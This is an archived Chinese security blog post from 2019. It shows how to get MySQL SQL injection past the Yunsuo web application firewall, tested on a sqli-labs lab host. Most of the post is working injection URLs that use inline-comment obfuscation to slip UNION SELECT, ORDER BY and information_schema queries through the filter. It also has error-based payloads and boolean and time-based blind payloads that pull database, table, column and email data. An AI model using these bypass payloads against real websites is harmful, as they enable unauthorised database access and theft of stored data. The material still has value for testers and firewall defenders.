---
title: Bypass MySQL Yunsuo | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/bypass-mysql-yunsuo
published_at: '2019-10-12'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- MySQL
- SQL 注入
- WAF 绕过
- 云锁
summary: 我手工测得时候发现云锁对盲注友好的很，对于and之后的比较运算符以及字符串截取函数几乎上不拦截，甚至是不用绕。
license: 版权归原作者所有
content_hash: sha256:8824e0d5188821302479aef8bd6912e6b009bfb12e7d9264405e029b3dc52f08
---

> **原文标题**：Bypass MySQL Yunsuo | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/bypass-mysql-yunsuo>
> **发布日期**：2019-10-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# Bypass MySQL Yunsuo

我手工测得时候发现云锁对盲注友好的很，对于and之后的比较运算符以及字符串截取函数几乎上不拦截，甚至是不用绕。

Y4er2019年10月12日3 分钟阅读

[#MySQL](/tags/MySQL/)[#SQL 注入](/tags/SQL%20%E6%B3%A8%E5%85%A5/)[#WAF 绕过](/tags/WAF%20%E7%BB%95%E8%BF%87/)[#云锁](/tags/%E4%BA%91%E9%94%81/)

文章目录

[判断注入](#判断注入)[判断字段数](#判断字段数)[联合查询](#联合查询)[报错注入](#报错注入)[盲注](#盲注)[布尔盲注](#布尔盲注)[时间盲注](#时间盲注)[总结](#总结)

开锁

继上文《Bypass MySQL Safedog》。

## 判断注入

智障云锁不拦截and or

```
http://172.16.1.157/sql/Less-1/?id=1' and 1=1 -- +	正常
http://172.16.1.157/sql/Less-1/?id=1' and 1=2 -- +	不正常
```

## 判断字段数

```
http://172.16.1.157/sql/Less-1/?id=1' order by  -- +	拦截
http://172.16.1.157/sql/Less-1/?id=1' order  3 -- +		不拦截
http://172.16.1.157/sql/Less-1/?id=1' by 3 -- +			不拦截
```

那就打乱order by

```
http://172.16.1.157/sql/Less-1/?id=1' order/*!50000*/ by 3 -- +	正常
http://172.16.1.157/sql/Less-1/?id=1' order/*!50000*/ by 4 -- +	不正常
http://172.16.1.157/sql/Less-1/?id=1' order/*!50000by*/  3 -- +	正常
http://172.16.1.157/sql/Less-1/?id=1' order/*!50000by*/  4 -- +	不正常
```

## 联合查询

对union select的拦截比较狠，用all/distinct/distinctrow加内联注释打乱

```
http://172.16.1.157/sql/Less-1/?id=-1' union select 1,2,3 -- +	拦截
http://172.16.1.157/sql/Less-1/?id=-1' union all select 1,2,3 -- +	拦截
http://172.16.1.157/sql/Less-1/?id=-1' union all /*!select 1,2,3 -- +	不拦截
http://172.16.1.157/sql/Less-1/?id=-1' union all /*!select*/ 1,2,3 -- +	拦截
http://172.16.1.157/sql/Less-1/?id=-1' union all /*!00000select*/ 1,2,3 -- +	拦截
http://172.16.1.157/sql/Less-1/?id=-1' union /*!00000all*/ /*!00000select*/ 1,2,3 -- +	不拦截
```

得到结论为在关键字两边包裹内联，如：`/*!00000union*/`

```
http://172.16.1.157/sql/Less-1/?id=-1' /*!00000union*/ /*!00000all*/ /*!00000select*/ 1,2,3 -- +
http://172.16.1.157/sql/Less-1/?id=-1'  union/*!50000distinct /*!50000select*/1,2,database() -- '
http://172.16.1.157/sql/Less-1/?id=-1'  /*!00000union/*!00000 distinct*/ select 1,2,database/**/() -- +
http://172.16.1.157/sql/Less-1/?id=-1'  /*!00000union/*!00000 distinct select*/ 1,2,database/**/() -- +
http://172.16.1.157/sql/Less-1/?id=-1' /*!00000union *//*!00000 /*!distinct select*/ 1,2,database/**/() -- +
```

```
http://172.16.1.157/sql/Less-1/?id=-1' union /*!00000all*/ /*!00000select*/ 1,2,(select table_name) -- +	不拦截
http://172.16.1.157/sql/Less-1/?id=-1' union /*!00000all*/ /*!00000select*/ 1,2,(select table_name from) -- +	拦截
```

使用内联包裹关键字就可以了

库名

```
http://172.16.1.157/sql/Less-1/?id=-1' union /*!00000all*/ /*!00000select*/ 1,2,(/*!00000select*/ schema_name /*!00000from*/ information_schema.schemata  limit 0,1) -- +
```

表名

```
http://172.16.1.157/sql/Less-1/?id=-1' union /*!00000all*/ /*!00000select*/ 1,2,(/*!00000select*/ table_name /*!00000from*/ information_schema.tables where table_schema=database() limit 0,1) -- +
```

列名

```
http://172.16.1.157/sql/Less-1/?id=-1' union /*!00000all*/ /*!00000select*/ 1,2,(/*!00000select*/ column_name /*!00000from*/ information_schema.columns where table_name='emails' and table_schema=database() limit 0,1) -- +
```

查数据

```
http://172.16.1.157/sql/Less-1/?id=-1' union /*!00000all*/ /*!00000select*/ 1,2,(/*!00000select*/ email_id /*!00000from*/ emails  limit 0,1) -- +
```

## 报错注入

```
http://172.16.1.157/sql/Less-1/?id=-1' and /*!00000updatexml*/(1,concat(0x7e,user(),0x7e),1) -- +
```

## 盲注

我手工测得时候发现云锁对盲注友好的很，对于and之后的比较运算符以及字符串截取函数几乎上不拦截，甚至是不用绕。

### 布尔盲注

判断长度

```
http://172.16.1.157/sql/Less-1/?id=1' and length(database())=8 -- +
```

逐位

```
http://172.16.1.157/sql/Less-1/?id=1' and substr(database(),1,1)='s' -- +	http://172.16.1.157/sql/Less-1/?id=1' and left(database(),1)='s' -- +
```

查表

```
http://172.16.1.157/sql/Less-1/?id=1' and substr((/*!00000select*/ table_name /*!00000from*/ information_schema.tables limit 0,1),1,1)='C' -- +
```

可以发现跟上面联合查询一样的，只需要给关键字加内联就行了，布尔盲注就到这。

### 时间盲注

写到这发现if()和sleep()都不用绕。。。

```
http://172.16.1.157/sql/Less-1/?id=1' and if((user()='root@localhost'),sleep(5),1) -- +
```

用到select的时候就用内联就完事了。

## 总结

云锁相比安全狗来讲规则弱的太多了，尤其是对于盲注的拦截，简直不要太友好，对于into outfile也不拦截，算是给安全从业人员留了后路。

ps：有趣的是云锁官网用的是奇安信+云锁双waf

![20191013002322](./images/01.webp)

![20191013002442](./images/02.webp)

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**Java 反序列化基础**](/posts/java-deserialization-1/)

[下一篇 →**Bypass MySQL Safedog**](/posts/bypass-mysql-safedog/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2019年10月10日4 分钟阅读

## [Bypass MySQL Safedog](/posts/bypass-mysql-safedog/)

其实配合MySQL5.7的特性可以使用sys这个库来绕过，具体看chabug发的文章吧 注入bypass之捶狗开锁破盾。

[#MySQL](/tags/MySQL/)[#SQL 注入](/tags/SQL%20%E6%B3%A8%E5%85%A5/)[#WAF 绕过](/tags/WAF%20%E7%BB%95%E8%BF%87/)[#安全狗](/tags/%E5%AE%89%E5%85%A8%E7%8B%97/)

[→](/posts/bypass-mysql-safedog/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2019年5月23日3 分钟阅读

## [Mysql Read Client's File](/posts/mysql-read-client-file/)

我们可以伪造一个 MySQL 的服务端，甚至不需要实现 MySQL 的任何功能（除了向客户端回复 greeting package），当有客户端连接上这个假服务端的时候，我们就可以任意读取客户端的一个文件，当然前提是运行客户端的用户具有读取该文件的权限。

[#MySQL](/tags/MySQL/)

[→](/posts/mysql-read-client-file/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2019年4月30日7 分钟阅读

## [MySQL 注入学习](/posts/mysql-injection-learn/)

informationschema informationschema这这个数据库中保存了MySQL服务器所有数据库的信息。 如数据库名，数据库的表，表栏的数据类型与访问权限等。

[#MySQL](/tags/MySQL/)[#injection](/tags/injection/)

[→](/posts/mysql-injection-learn/)
